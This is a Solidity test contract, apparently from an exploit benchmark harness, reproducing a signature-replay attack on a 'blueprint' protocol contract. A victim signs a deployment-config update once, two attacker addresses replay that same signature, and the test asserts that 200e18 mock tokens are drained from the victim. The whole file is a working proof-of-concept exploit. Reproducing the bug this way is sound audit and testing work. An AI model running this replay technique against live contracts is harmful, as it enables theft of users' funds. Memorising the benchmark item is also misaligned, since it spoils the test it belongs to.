// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_268_L09_r1 is ExhibitHarness {
    uint256 private constant ALICE_PK = 0xA11CE;
    uint256 private constant BOB1_PK = 0xB0B1;
    uint256 private constant BOB2_PK = 0xB0B2;
    string private constant CONFIG = "updated-config";
    string private constant SERVER = "app.crestal.network";

    function exploit() internal override {
        address alice = vm.addr(ALICE_PK);
        address bob1 = vm.addr(BOB1_PK);
        address bob2 = vm.addr(BOB2_PK);

        _victim(alice);
        _attacker(bob1);
        _attacker(bob2);
        _protocol(address(blueprint));
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);

        _setupProtocol();
        _setupAlice(alice);

        bytes32 pid = bytes32(uint256(1));
        bytes32 requestID = _createAliceDeployment(alice, pid);

        bytes32 digest = blueprint.getRequestDeploymentDigest(pid, CONFIG, SERVER);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(ALICE_PK, digest);
        bytes memory sig = abi.encodePacked(r, s, v);

        uint256 beforeBal = mockToken.balanceOf(alice);

        vm.prank(bob1);
        blueprint.updateWorkerDeploymentConfigWithSig(address(mockToken), pid, requestID, CONFIG, sig);

        vm.prank(bob2);
        blueprint.updateWorkerDeploymentConfigWithSig(address(mockToken), pid, requestID, CONFIG, sig);

        uint256 afterBal = mockToken.balanceOf(alice);
        assertEq(beforeBal - afterBal, 200e18, "replay did not drain victim");
    }

    function _setupProtocol() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 0);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), 100e18);
    }

    function _setupAlice(address alice) private {
        mockToken.mint(alice, 1000e18);
        vm.prank(alice);
        mockToken.approve(address(blueprint), type(uint256).max);
    }

    function _createAliceDeployment(address alice, bytes32 pid) private returns (bytes32 requestID) {
        vm.prank(alice);
        requestID = blueprint.createAgentWithToken(
            pid,
            "proposal",
            workerAddress,
            "server",
            address(mockToken)
        );
    }
}
